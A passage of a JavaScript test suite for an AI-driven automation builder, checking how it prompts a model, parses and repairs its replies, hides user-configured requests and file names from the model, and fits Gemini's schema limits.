  for (const [k, t] of Object.entries(said)) ok(!/Gift for Anna|Rent is late|noteTitle/.test(t), "no note title in what goes out: " + k);
  const echo = JSON.parse(/^Open pill \(JSON\):\n(.+)$/m.exec(own)[1]);
  ok(echo.steps[0].note === TEA && echo.steps[1].yesSteps[0].note === RENT && echo.steps[1].noSteps[0].yesSteps[0].note === TEA, "the notes' ids are shown: " + JSON.stringify(echo));
  const edit = (steps) => A.parseReply(JSON.stringify({ action: "edit", pill: { ...echo, steps } }), ec);
  const back = edit(echo.steps);
  ok(back.ok && !back.warnings.length && A.diffPill(open, back.pill, ec).changes === 0 && JSON.stringify(back.pill.steps).match(/Gift for Anna|Rent is late/g).length === 3, "an edit's echo changes nothing, its titles back: " + JSON.stringify(back.pill.steps));
  const moved = edit([{ type: "note", note: RENT }, { type: "note", note: "new" }, { type: "note" }]).pill.steps;
  ok(moved[0].noteTitle === "Rent is late" && !("noteTitle" in moved[1]) && !("noteTitle" in moved[2]), "a moved step has its own note's title, another note none: " + JSON.stringify(moved));
}

// Edits: the look kept or cleared, steps left out, input and hint kept, recordings on the steps that name them
{
  const cat = require(path.join(__dirname, "agent-eval.catalog.json"));   // the page's own catalog (every step type)
  const open = { label: "Ask", input: "prompt", hint: "Ask anything", icon: "globe", showIf: { test: "link" }, apps: ["code.exe"],
    steps: [{ type: "ai", panel: true, model: "haiku", message: "{prompt}" }, { type: "open", url: "https://a.test" }, { type: "actions", actions: [{ k: "A" }], speed: 2 }, { type: "actions", actions: [{ k: "B" }] }] };
  const ec = Object.assign({}, cat, { pill: open });
  const sys = A.systemParts(ec)[1];
  ok(!/"k":"A"/.test(sys) && /"recording":"#1"/.test(sys) && /"recording":"#2"/.test(sys), "the prompt shows recordings by number, not their content");
  const rn = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask it" } }), ec);
  ok(rn.ok && rn.pill.steps.length === 4 && rn.pill.input === "prompt" && rn.pill.hint === "Ask anything" && !("icon" in rn.pill) && !rn.warnings.length, "a rename may leave steps, input, hint and the look out: all kept");
  ok(A.diffPill(open, rn.pill, ec).label === "Ask" && A.diffPill(open, rn.pill, ec).changes === 1, "and counts as one change");
  const cl = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: "auto", iconOnly: false, showIf: { test: "always" }, apps: [] } }), ec);
  ok(cl.pill.icon === "auto" && cl.pill.iconOnly === false && cl.pill.showIf === null && cl.pill.apps.length === 0, "auto / false / always / [] clear the look");
  ok(A.diffPill(open, cl.pill, ec).look.join() === "icon,showIf,apps", "the cleared look is in the diff: " + A.diffPill(open, cl.pill, ec).look);
  // Site (the page in the browser in front): a show-if, an If and a condition in conds keep their sites, trimmed and
  // lowercased (the page makes each a host: state.js normSites); with none, the show-if is left out and the If lacks them
  const site = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Yt", showIf: { source: "site", test: "is", sites: [" YouTube.com ", ""] }, steps: [
    { type: "if", source: "site", test: "is-not", sites: ["github.com"], yesSteps: [{ type: "stop" }] },
    { type: "if", conds: JSON.stringify([{ source: "site", test: "is", sites: ["a.example"] }, { source: "app", test: "is", apps: ["chrome.exe"] }]), match: "any", yesSteps: [{ type: "stop" }] }] } }), cat);
  const [s1, s2] = site.ok ? site.pill.steps : [{}, {}];
  ok(site.ok && JSON.stringify(site.pill.showIf) === '{"source":"site","test":"is","sites":["youtube.com"]}' && s1.source === "site" && s1.test === "is-not" && JSON.stringify(s1.sites) === '["github.com"]'
    && JSON.stringify(s2.conds && s2.conds[0]) === '{"source":"site","test":"is","sites":["a.example"]}' && s2.match === "any" && !site.warnings.length,
  "a site show-if, a site If and a site condition keep their sites: " + JSON.stringify(site.pill && { showIf: site.pill.showIf, steps: site.pill.steps }) + " " + site.warnings.join(" | "));
  const noSite = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Yt", showIf: { source: "site", test: "is", sites: [] }, steps: [{ type: "if", source: "site", test: "is", yesSteps: [{ type: "stop" }] }] } }), cat);
  ok(noSite.ok && !("showIf" in noSite.pill) && noSite.warnings.some((w) => /show only when/.test(w)) && A.lacks(noSite.pill.steps[0]).some((l) => l.msg === "No sites chosen"),
    "no sites: the show-if is left out with a warning, the If lacks its sites: " + noSite.warnings.join(" | "));
  // An uploaded icon's name comes from the user's own file: the model gets a stand-in, and its echo is the real icon again
  {
    const NAME = "file:Private Scan.png", up = Object.assign({}, cat, { pill: Object.assign({}, open, { icon: NAME }) });
    const parts = A.systemParts(up).join("\n"), said = JSON.parse(/^Open pill \(JSON\):\n(.+)$/m.exec(parts)[1]).icon;
    ok(!parts.includes("Private Scan") && !parts.includes("file:Private") && said === "uploaded icon", "the prompt holds a stand-in, nothing of the file name: " + said);
    const echo = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: said } }), up);
    ok(echo.pill.icon === NAME && !echo.warnings.length && !A.diffPill(up.pill, echo.pill, up).look.length, "an edit echoing the stand-in keeps the uploaded icon, unchanged in the diff: " + echo.pill.icon);
    const left = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask" } }), up);
    ok(!("icon" in left.pill) && !left.warnings.length, "an edit leaving the icon out keeps it, as before");
    const made = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Copy", steps: [{ type: "copy" }], icon: said } }), up);
    ok(made.pill.icon === NAME && !made.warnings.length, "a copy of the open pill gets its icon: " + made.pill.icon);
    const set = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: "globe" } }), up), off = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: "auto" } }), up);
    ok(set.pill.icon === "globe" && off.pill.icon === "auto", "it can still change the icon or clear it");
    for (const [what, name, c] of [["its own pill's name", NAME, up], ["another name", "file:Other.png", up], ["a name on a library icon's pill", "file:Other.png", ec]]) {
      const r = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: name } }), c);
      ok(!("icon" in r.pill) && r.warnings.some((w) => w.includes("no icon called")), "a file: name from the model is an unknown icon (" + what + "): " + JSON.stringify(r.warnings));
    }
    const stray = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: said } }), ec);
    ok(!("icon" in stray.pill) && stray.warnings.some((w) => w.includes("no icon called")), "the stand-in on a pill with no uploaded icon is an unknown icon");
    // (a library icon goes by name, as it did)
    ok(JSON.parse(/^Open pill \(JSON\):\n(.+)$/m.exec(A.systemParts(ec)[1])[1]).icon === "globe", "the prompt names a library icon");
    const lib = Object.assign({}, cat, { pill: Object.assign({}, open, { icon: "tabler:home" }) });
    const kept = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: "tabler:home" } }), lib), plain = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", icon: "globe" } }), ec);
    ok(kept.pill.icon === "tabler:home" && plain.pill.icon === "globe" && !kept.warnings.length && !plain.warnings.length, "an edit echoing a library icon keeps it, from any library");
  }
  const mv = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Ask", steps: [{ type: "actions" }, { type: "ai", panel: true, message: "{prompt}" }, { type: "actions", recording: "#2" }] } }), ec);
  A.keepSetups(open.steps, mv.pill.steps);
  const acts = mv.pill.steps.filter((s) => s.type === "actions");
  ok(!acts[0].actions.length && acts[1].actions[0].k === "B" && acts.every((s) => !("recording" in s)), "a recording goes to the step that names it; a new one stays empty");
  const same = [{ type: "actions" }, { type: "actions" }];
  A.keepSetups(open.steps, same);
  ok(same[0].actions[0].k === "A" && same[0].speed === 2 && same[1].actions[0].k === "B", "none named, as many steps as recordings: in order");
  const cr = A.parseReply(JSON.stringify({ action: "create", pill: { label: "R", steps: [{ type: "actions", recording: "#1" }, { type: "api", setup: "#2" }] } }), cat);
  ok(!("recording" in cr.pill.steps[0]) && !("setup" in cr.pill.steps[1]), "a new pill keeps no set-up number");
  // an API call's request and a program are the user's too: the model sees "#n" and the edit gets them back by it
  const set = { label: "Up", steps: [{ type: "api", method: "POST", url: "https://x.test/a", headers: "Authorization: Bearer {key.x}", body: "{selection}" }, { type: "run", command: "notepad.exe", args: "{files}" }] };
  const sc = Object.assign({}, cat, { pill: set }), ssys = A.systemParts(sc)[1];
  ok(!/x\.test|notepad/.test(ssys) && /"setup":"#1"/.test(ssys) && /"setup":"#2"/.test(ssys), "the prompt shows an API call and a program by number, not their content");
  const se = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Up", steps: [{ type: "copy", text: "{selection}" }, { type: "run", setup: "#2" }, { type: "api", setup: "#1" }] } }), sc);
  A.keepSetups(set.steps, se.pill.steps);
  ok(se.ok && !se.warnings.length && se.pill.steps[1].command === "notepad.exe" && se.pill.steps[1].args === "{files}" && se.pill.steps[2].url === "https://x.test/a" && se.pill.steps[2].method === "POST"
    && !("setup" in se.pill.steps[1]) && !("setup" in se.pill.steps[2]), "each goes back to the step that names it, moved or not");
  // New copy each time goes with its program, hidden from the model too
  const copies = { label: "Up", steps: [{ type: "run", command: "notepad.exe", args: "", newCopy: true }] }, kc = Object.assign({}, cat, { pill: copies });
  const kept = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Up", steps: [{ type: "run", setup: "#1" }] } }), kc);
  A.keepSetups(copies.steps, kept.pill.steps);
  ok(!/newCopy/.test(A.systemParts(kc)[1]) && kept.pill.steps[0].newCopy === true && kept.pill.steps[0].command === "notepad.exe", "an edit keeps newCopy");
  // an edit may turn it on and keeps the program; a program-less step shows it, as nothing else would keep it
  const plainRun = { label: "Up", steps: [{ type: "run", command: "notepad.exe", args: "" }] }, on = A.parseReply(JSON.stringify({ action: "edit", pill: { label: "Up", steps: [{ type: "run", setup: "#1", newCopy: true }] } }), Object.assign({}, cat, { pill: plainRun }));
  A.keepSetups(plainRun.steps, on.pill.steps);
  ok(on.pill.steps[0].newCopy === true && on.pill.steps[0].command === "notepad.exe", "an edit turns newCopy on: " + JSON.stringify(on.pill.steps));
  ok(/"type":"run","newCopy":true/.test(A.systemParts(Object.assign({}, cat, { pill: { label: "Up", steps: [{ type: "run", command: "", args: "", newCopy: true }] } }))[1]), "an unfilled run shows its newCopy");
  // The builder never writes a request, a program or a script: those steps come with no fields, the user sets them up
  ok(Object.keys(A.SPECS.api.fields).join() === "setup" && Object.keys(A.SPECS.run.fields).join() === "setup,newCopy", "API call and Run a program: nothing for the model to fill in");
  const wrote = A.parseReply(JSON.stringify({ action: "create", pill: { label: "W", steps: [{ type: "api", url: "https://x.test", body: "{selection}" }, { type: "run", command: "calc.exe" }] } }), cat);
  ok(wrote.ok && wrote.pill.steps[0].url === "https://" && !wrote.pill.steps[0].body && !wrote.pill.steps[1].command && A.needsRepair(wrote), "what it writes there anyway is dropped and repaired: " + JSON.stringify(wrote.warnings));
  // A part no step does: the builder leaves an unfilled API call, Record and replay or Run a program there, with no fields
  const sys0 = A.systemParts(cat)[0];
  ok(/- A part no step can do .*api \(the user sets up the request\), actions \(.*\), run \(.*\), each with no fields\. Never write a request, program or script yourself/.test(sys0) && sys0.includes('No step prints: {"action":"create","pill":{"label":"Print","steps":[{"type":"run"}]}}'), "the prompt teaches the gap rule with one example");
  const gap = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Gaps", steps: [{ type: "api" }, { type: "actions" }, { type: "run" },
    { type: "if", test: "link", yesSteps: [{ type: "run" }] }] }, note: "Set them up." }), cat);
  const gs = gap.ok ? gap.pill.steps : [];
  ok(gap.ok && gs.map((s) => s.type).join() === "api,actions,run,if" && gs[3].yesSteps.length === 1 && !A.needsRepair(gap) && !gap.warnings.length && gap.note === "Set them up.", "unfilled gap steps are kept, lanes too, and not repaired: " + JSON.stringify(gap.warnings));
  ok(gs[0].url === "https://" && gs[0].method === "GET" && !gs[0].headers && !gs[0].body && gs[2].command === "", "with the step's stock values");
  ok([gs[0], gs[1], gs[2], gs[3].yesSteps[0]].every((s) => A.needsFill(s)), "each one is to fill in");
  const slack = { type: "api", url: "https://slack.com/api/chat.postMessage", headers: "Authorization: Bearer {key.slack}" };
  ok(!A.needsFill(slack) && A.needsFill(slack, () => false) && !A.needsFill(slack, (n) => n === "slack"), "an API call naming a key the user hasn't saved is still to fill in");
  const msgs = (l) => l.map((x) => x.msg).join();
  ok(msgs(A.lacks(slack, () => false)) === "No key named slack" && msgs(A.lacks({ type: "api", url: "", headers: "X-Token:" })) === "No web address,No value for X-Token"
    && msgs(A.lacks({ type: "if", conds: [{ source: "app", test: "is" }, { test: "weekday" }] })) === "No apps chosen,No days chosen" && !A.lacks({ type: "ask", mode: "type" }).length
    && msgs(A.lacks({ type: "ai", message: "{selection}" })) === "No instruction" && !A.lacks({ type: "ai", message: "{prompt}" }).length, "what a step lacks, one label each");
  const lk = A.lacks({ type: "api", url: "https://", headers: "Authorization: Bearer {key.slack}\nX-Token:", body: "{key.other}" }, () => false);
  ok(JSON.stringify(lk.map((x) => [x.field, x.key || ""])) === JSON.stringify([["url", ""], ["headers", ""], ["headers", "slack"]]), "and the field each is about, a key's name; a body's key isn't one to save: " + JSON.stringify(lk));
  // a key in a sent body won't run, saved or not (GET sends none)
  const kb = (method, has) => msgs(A.lacks({ type: "api", method, url: "https://x.test", body: "{\"k\": \"{key.openai}\"}" }, has));
  ok(kb("POST", () => true) === "A model's key goes only in a header or the address" && kb("delete", () => false) === "A model's key goes only in a header or the address" && kb("POST") === "A model's key goes only in a header or the address" && kb("GET", () => false) === "",
    "a key in the body: " + [kb("POST", () => true), kb("delete", () => false), kb("GET", () => false)].join("|"));
}

// Speech is Rondell's own voice input: an Input step that listens, its text read by the steps after it; the note never
// makes up a key or setting; Stop ends a lane; no removed field or step is taught
{
  const cat = pageCat(), sys0 = A.systemParts(cat)[0];
  ok(/\n- Speech \(transcribe, dictate.*\{"type":"ask","mode":"type","question":"Say it","listen":true,"id":"s1"\}; what was said is \{s1\.text\}/.test(sys0)
    && /listen: true\/false \(type: the bar listens as it opens and writes what the user says/.test(sys0) && !A.systemPrompt(CAT).includes("- Speech"), "the prompt teaches speech as an Input step that listens (with Input in the catalog)");
  ok(/never a key, account, setting or install to set up/.test(sys0), "the note never makes up something to set up");
  ok(/\n- stop: Stop\. .*No fields\./.test(sys0) && /to end the pill put a stop step in the lane/.test(sys0) && !/yesText|noText|outcome|- answer: |"type":"answer"|Show an answer/.test(sys0), "Stop ends a lane; no outcome fields or Show an answer step");
  let r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Voice summary", steps: [{ type: "ask", id: "s1", mode: "type", question: "Say it", listen: true },
    { type: "ai", panel: true, web: false, message: "Summarize this:\n{s1.text}" }] } }), cat);
  ok(r.ok && !r.warnings.length && r.pill.input === "none" && r.pill.steps[0].listen === true && r.pill.steps[1].panel === true && r.pill.steps[1].message.endsWith("{s1.text}"),
    "listen, then what was said in the chat panel: clean, no typing first: " + (r.warnings || []).join(" | "));
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "V", steps: [{ type: "ask", id: "s1", mode: null, listen: true }, { type: "paste", text: "{s1.text}" }] } }), cat);
  ok(r.ok && !r.warnings.length && r.pill.steps[0].mode === "type", "listen without a mode is Type it, so its text is there: " + (r.warnings || []).join(" | "));
  r = A.parseReply(A.mockReply({ message: "i want it transcribed and summerized and shown in the chat pannel", system: A.systemParts(cat), modelId: "haiku" }, cat.models), cat);
  ok(r.ok && !A.needsRepair(r) && r.pill.steps.map((s) => s.type).join() === "ask,ai" && r.pill.steps[0].listen === true, "mock: a misspelt request");
  // Gemini writes properties only in the schema's order: every step the prompt shows (its rules' too) and the open pill
  // keep that order, or the model copies a later field first and can't write the ones before it
  const g = A.buildSchema(cat, "google", 2), order = {};
  const note = (u) => u.anyOf.forEach((v) => { order[v.properties.type.enum[0]] = v.propertyOrdering || Object.keys(v.properties); Object.values(v.properties).forEach((p) => p.items && p.items.anyOf && note(p.items)); });
  note(g.properties.pill.properties.steps.items);
  const pillOrder = g.properties.pill.propertyOrdering, bad = [];
  const check = (st) => { if (!st || typeof st !== "object") return; if (Array.isArray(st)) return st.forEach(check);
    if (st.type && order[st.type]) { const ks = Object.keys(st).filter((k) => order[st.type].includes(k)); if (ks.join() !== order[st.type].filter((k) => ks.includes(k)).join()) bad.push(JSON.stringify(st).slice(0, 80)); }
    if (st.label && st.steps) { const ks = Object.keys(st).filter((k) => pillOrder.includes(k)); if (ks.join() !== pillOrder.filter((k) => ks.includes(k)).join()) bad.push("pill " + ks); }
    Object.values(st).forEach(check); };
  const objs = (text) => [...text.matchAll(/\{"(?:type|label|action)".*?\}(?=[;.,]?( |$))/gm)].map((m) => { try { return JSON.parse(m[0]); } catch (e) { return null; } }).filter(Boolean);
  const ep = Object.assign({}, cat, { pill: { label: "E", input: "prompt", hint: "Ask", showIf: { test: "link" }, steps: [{ type: "ai", id: "s1", panel: true, web: false, message: "{prompt}" }, { type: "if", noSteps: [{ type: "stop" }], test: "link", source: "selection" }] } });
  const shownOpen = JSON.parse(/^Open pill \(JSON\):\n(.+)$/m.exec(A.systemParts(ep)[1])[1]);
  const seen = objs(sys0);
  seen.forEach(check); check(shownOpen);
  ok(seen.length >= 15 && !bad.length && Object.keys(shownOpen).join() === "label,steps,input,hint,showIf", "examples, rule lines and the open pill in the schema's order: " + seen.length + " " + bad.join(" | "));
}

// Data flow (docs/data-flow.md): what each step gives, ids, references to an earlier step's fields, checked
{
  const cat = pageCat();
  const sys = A.systemPrompt(cat);
  ok(/- screenshot: .*Gives: picture \(picture\), area \(spot\), screen, area_cx, .*area_height \(number\)\./.test(sys), "the prompt says what a Screenshot gives");
  ok(!/- (find|jev): /.test(sys) && /a spot, then also s2\.q1_found\) and s2\.q1_confidence/.test(sys), "no Find on screen or Ask Jev step: what an Ask AI question gives");
  ok(sys.includes("{s2.x} (step s2's x)") && sys.includes('"id": "s1"') && /- box: .*Fields: where \(the spot: "\{s2\.spot\}"/.test(sys) && /- click: .*Fields: where .*part: centre\|left/.test(sys)
    && /"where": "\{s2\.spot\}" of the nearest find question before it; never write X\/Y numbers/.test(sys), "references, ids and the spot that Render element and Click take are explained");
  ok(!/^\{box\}:/m.test(sys) && /^\{time\}: the time/m.test(sys) && /^\{confidence\}:/m.test(sys) && /^\{app\}:/m.test(sys) && /^\{files\}:/m.test(sys) && /^\{uuid\}:/m.test(sys), "{box} is no longer offered; the new built-ins and confidence are");
  ok(sys.includes('Find on screen: {"label":"Find on screen","steps":[{"type":"screenshot","id":"s1"},{"type":"ai","model":"jev","questions":[{"id":"","kind":"find","name":"Found spot","text":"{prompt}"}],"input":"{s1.picture}","id":"s2"},{"type":"box","where":"{s2.spot}"},{"type":"ask","options":["Click it","Cancel"],"id":"s4"},{"type":"if","source":"s4.choice","test":"contains","values":["Click it"],"yesSteps":[{"type":"click","where":"{s2.spot}","part":"centre","button":"left","dx":"0","dy":"0","id":"s6"}]}],"input":"prompt","hint":"Where is…"}'),
    "the recipe example writes ids and references, without what the reply can't send");
  const find = (last) => JSON.stringify({ action: "create", pill: { label: "Find it", input: "prompt", steps: [{ type: "screenshot", id: "s1" }, FIND, last] } });
  let r = A.parseReply(find({ type: "box", where: "{s2.spot}", color: "#22aa55", stays: "3" }), cat);
  ok(r.ok && !r.warnings.length && r.pill.steps.map((s) => s.id).join() === "s1,s2,s3" && r.pill.steps[2].where === "{s2.spot}" && r.pill.steps[2].stays === 3 && r.pill.input === "prompt",
    "find it and mark it: clean, its ids, the box at step s2's spot: " + (r.warnings || []).join(" | "));
  r = A.parseReply(find({ type: "click", where: "{s2.spot}", part: "topright", button: "double", dx: "-4", dy: "0" }), cat);
  ok(r.ok && !r.warnings.length && r.pill.steps[2].part === "topright" && r.pill.steps[2].button === "double" && r.pill.steps[2].dx === "-4" && A.risks(r.pill.steps, cat).includes("Clicks on the screen"),
    "find it and click it: clean, and flagged: " + (r.warnings || []).join(" | "));
  ok(!A.parseReply(find({ type: "box", where: "{s1.area}" }), cat).warnings.length && !A.parseReply(find({ type: "click", where: "120, 340, 140, 40" }), cat).warnings.length, "a Screenshot's area or a literal spot is a place too");
  // isSpot takes what base.js parseSpot takes (data-flow-spot.test.js checks that one)
  const spotOk = ["-10.5, 2.5, 3, 4", "0x10, 1, 2, 3", "1e3 1 2 3", "1, 1, -0.4, 3", "1, 1, -0.6, 3", "1, 2, 0, 0", "1, 2, 3"]
    .map((w) => !A.parseReply(find({ type: "click", where: w }), cat).warnings.some((x) => /^where in Click takes/.test(x)));
  ok(spotOk.join() === "true,false,true,true,false,true,false", "a literal spot as parseSpot reads it: no hex, no negative size once rounded: " + spotOk.join());
  r = A.parseReply(find({ type: "box", where: "{s4.spot}" }), cat);
  ok(A.needsRepair(r) && r.warnings.some((w) => /^\{s4\.spot\} in Render element: s4 isn't a step before it$/.test(w)), "a reference to no earlier step: a repair: " + r.warnings.join(" | "));
  r = A.parseReply(find({ type: "click", where: "{s2.spot_cx}" }), cat);
  ok(A.needsRepair(r) && r.warnings.some((w) => /\{s2\.spot_cx\} in Click: spot_cx is a number, where takes a spot/.test(w)), "a part isn't a spot: " + r.warnings.join(" | "));
  r = A.parseReply(find({ type: "box", where: "{s2.spot_left}, {s2.spot_top}, 100, 40" }), cat);
  ok(A.needsRepair(r) && r.warnings.some((w) => /^where in Render element takes "\{s2\.spot\}"/.test(w)), "X/Y numbers made up of parts: a repair: " + r.warnings.join(" | "));
  r = A.parseReply(find({ type: "box", x: "{s2.x}", y: "{s2.y}", width: "{s2.width}", height: "{s2.height}" }), cat);
  ok(A.needsRepair(r) && r.warnings.some((w) => /Ignored x on Render element/.test(w)) && r.warnings.some((w) => /Render element has no where/.test(w)), "the old x, y, width, height: a repair: " + r.warnings.join(" | "));
  r = A.parseReply(find({ type: "box", where: "{s2.spot}", color: "{s1.picture}" }), cat);
  ok(r.warnings.some((w) => /\{s1\.picture\}.*a picture, color takes text/.test(w)), "a picture in text: " + r.warnings.join(" | "));
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "if", test: "link", yesSteps: [{ type: "ai", id: "s2", instruction: "x" }] }, { type: "paste", text: "{s2.answer}" }] } }), cat);
  ok(r.warnings.some((w) => /\{s2\.answer\} in Paste text: s2 isn't a step before it/.test(w)), "a step inside an earlier step's lane isn't on the path");
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "ai", id: "s1", instruction: "x" }, { type: "if", test: "link", noSteps: [{ type: "paste", text: "{s1.answer}" }] }] } }), cat);
  ok(r.ok && !r.warnings.length, "a lane's step reads a step before its owner");
  r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "I", steps: [{ type: "ai", id: "s3", instruction: "x" }, { type: "ai", id: "s3", instruction: "y" }, { type: "paste", id: "bad" }, { type: "screenshot" }] } }), cat);
  ok(r.pill.steps.map((s) => s.id).join() === "s3,s1,s2,s4" && !r.warnings.length, "a repeated or bad id: the lowest free number, no warning: " + r.pill.steps.map((s) => s.id));
  ok(A.giveIds([{ id: "s2" }, { yesSteps: [{}] }, { id: "s01" }]).map((s) => s.id).join() === "s2,s1,s4" , "giveIds: step order, lanes after their step");
  ok(A.riskOf({ type: "open", url: "https://x.test/?q={s1.answer}" }) === "Sends the result to x.test" && A.riskOf({ type: "open", url: "{s2.answer}" }) === null,
    "an open link with a step's field sends it; one that starts with it goes where it points");
  ok(A.diffPill({ steps: [{ type: "paste", text: "{result}", id: "s2" }] }, { steps: [{ type: "paste", text: "{result}", id: "s5" }] }, cat).changes === 0, "an id is no change");
  const ec = Object.assign({}, cat, { pill: { label: "F", input: "prompt", steps: [{ type: "screenshot", id: "s1" }, FIND, { type: "box", id: "s3", where: "{s2.spot}" }] } });
  const v = A.systemParts(ec)[1];
  ok(v.includes('{"type":"screenshot","id":"s1"}') && v.includes('{"type":"box","where":"{s2.spot}"}') && !v.includes('"id":"s3"'), "the open pill: ids on the steps that give something");
  // its schema: an id on the steps that give something, Render element's and Click's where, and two levels for Gemini still
  const g = A.buildSchema(cat, "google", 2), top = g.properties.pill.properties.steps.items.anyOf, vt = (l, t) => l.find((x) => x.properties.type.enum[0] === t);
  ok(vt(top, "screenshot").properties.id && vt(top, "ai").properties.id && !vt(top, "paste").properties.id && !vt(top, "click").properties.id, "an id field only on the steps that give something");
  ok(Object.keys(vt(top, "box").properties).join() === "type,where,color,stays,animation" && vt(top, "box").required.join() === "type,where", "Render element: where and its look");
  ok(Object.keys(vt(top, "click").properties).join() === "type,where,part,button,dx,dy" && vt(top, "click").required.join() === "type,where", "Click: where, part, button, dx, dy");
  const lane = vt(top, "if").properties.yesSteps.items.anyOf;
  ok(!vt(lane, "screenshot") && !vt(lane, "box") && !vt(lane, "click") && vt(lane, "ai") && lane.length === top.filter((x) => !(A.SPECS[x.properties.type.enum[0]] || {}).top).length, "no Screenshot, Find on screen, Render element, Click or other top-only step in a lane");
  const pk = A.schemaFor(cat, "google");
  ok(pk.depth === 2 && pk.stats.bytes <= 24000 && A.schemaFor(cat, "anthropic").depth === 3 && A.schemaFor(cat, "openai").depth === 3, "Gemini keeps two levels, Claude and OpenAI all three: Gemini " + pk.stats.bytes + " bytes");
  // the mock builder: "find the X button and mark it", and one whose reference points ahead until it's repaired
  const mreq = (message) => ({ message, system: A.systemParts(cat), modelId: "haiku" });
  r = A.parseReply(A.mockReply(mreq("find the X button and mark it"), cat.models), cat);
  ok(r.ok && !A.needsRepair(r) && r.pill.steps.map((s) => s.type).join() === "screenshot,ai,box" && r.pill.input === "prompt" && r.pill.steps[2].where === "{s2.spot}", "mock: find the X button and mark it");
  r = A.parseReply(A.mockReply(mreq("find the X button and click it"), cat.models), cat);
  ok(r.ok && !A.needsRepair(r) && r.pill.steps.map((s) => s.type).join() === "screenshot,ai,click" && r.pill.steps[2].where === "{s2.spot}", "mock: find the X button and click it");
  const bad = A.parseReply(A.mockReply(mreq("find the X button and mark it, bad ref"), cat.models), cat);
  ok(A.needsRepair(bad), "mock: a reference that points ahead first");
  r = A.parseReply(A.mockReply(mreq(A.repairMessage("find the X button and mark it, bad ref", "…", bad)), cat.models), cat);
  ok(r.ok && !A.needsRepair(r), "and a clean one when asked to fix it");
  ok(!A.needsFill({ type: "find" }) && A.needsFill({ type: "jev" }), "Find on screen has no question to fill in");
}

// Gemini's responseSchema as sent, checked against its OpenAPI subset and its size: Gemini 3.5 Flash Lite refuses a schema
// with 345 properties written out (or 354, the data-flow steps' two levels) with a bare 400 "Request contains an invalid
// argument.", which agent_build doesn't retry as plain JSON; 335 passed
{
  const cat = pageCat();
  const KEYS = new Set(["type", "enum", "properties", "required", "propertyOrdering", "items", "anyOf"]), TYPES = new Set(["string", "number", "integer", "boolean", "array", "object"]);
  const gemini = (schema) => {
    const bad = [];
    let props = 0;
    const check = (s, at) => {
      for (const k of Object.keys(s)) if (!KEYS.has(k)) bad.push(at + ": " + k);
      if (s.anyOf) { if (!s.anyOf.length || s.type) bad.push(at + ": anyOf"); s.anyOf.forEach((x, i) => check(x, at + "/" + i)); return; }
      if (!TYPES.has(s.type)) bad.push(at + ": type " + s.type);
      if (s.enum && (s.type !== "string" || !s.enum.length || s.enum.some((v) => typeof v !== "string"))) bad.push(at + ": enum");
      if (s.type === "array") { if (s.items) check(s.items, at + "/items"); else bad.push(at + ": items"); }
      if (s.type !== "object") return;
      const ks = Object.keys(s.properties || {});
      props += ks.length;
      if (!ks.length || (s.required || []).some((k) => !ks.includes(k)) || (s.propertyOrdering && s.propertyOrdering.join() !== ks.join())) bad.push(at + ": properties");
      ks.forEach((k) => check(s.properties[k], at + "/" + k));
    };
    check(JSON.parse(schema), "");
    return { bad, props, bytes: schema.length };
  };
  const g = A.schemaFor(cat, "google"), gs = gemini(g.schema);
  ok(g.depth === 2 && !gs.bad.length && gs.props <= 330 && gs.bytes <= 24000, "Gemini: two levels in its OpenAPI subset, at most 330 properties and 24 KB: " + JSON.stringify(gs).slice(0, 300));
  // Site within that: the show-if's sites and the pill's own If's (top: a lane's If has none, as its apps)
  {
    const pill = JSON.parse(g.schema).properties.pill.properties, ifOf = (l) => l.items.anyOf.find((v) => v.properties.type.enum[0] === "if");
    const top = ifOf(pill.steps), lane = ifOf(top.properties.yesSteps);
    ok(pill.showIf.properties.source.enum.includes("site") && "sites" in pill.showIf.properties && "sites" in top.properties && !("sites" in lane.properties) && !("apps" in lane.properties),
      "Gemini's schema has Site in the show-if and the pill's own If, not a lane's: " + Object.keys(top.properties).join());
  }
  const local = JSON.parse(JSON.stringify(cat));   // a model on this PC is a writing model like any other: an enum value, no property
  local.models.push({ id: "qwen", name: "Qwen", provider: "local", model: "qwen3.5:2b" });
  local.checks = [{ id: "qwen", name: "Qwen" }];   // (an older catalog's: never offered for questions)
  const gl = gemini(A.schemaFor(local, "google").schema);
  ok(A.schemaFor(local, "google").depth === 2 && gl.props <= 330 && gl.props === gs.props && !/yes or no questions only|on this PC, for/i.test(A.systemParts(local)[0]), "and with a model on this PC, never offered for questions: " + gl.props);
  ok(gemini(JSON.stringify(A.buildSchema(cat, "google", 2))).props === A.schemaStats(A.buildSchema(cat, "google", 2)).props && A.schemaFor(Object.assign({}, cat, { steps: cat.steps.concat(cat.steps.map((d) => Object.assign({}, d, { type: d.type + "2" }))) }), "google").depth < 2,
    "schemaStats counts the same properties, and a schema over the limit loses a level");
  // what the lanes leave out still comes back: a lane's ids from giveIds, a pill in play with a lane field the schema lacks as plain JSON
  const lr = A.parseReply(JSON.stringify({ action: "create", pill: { label: "L", steps: [{ type: "if", test: "link", yesSteps: [{ type: "ai", instruction: "x" }, { type: "paste" }] }] } }), cat);
  ok(lr.ok && !lr.warnings.length && lr.pill.steps[0].yesSteps.every((s) => /^s\d+$/.test(s.id)), "a lane's steps get their ids");
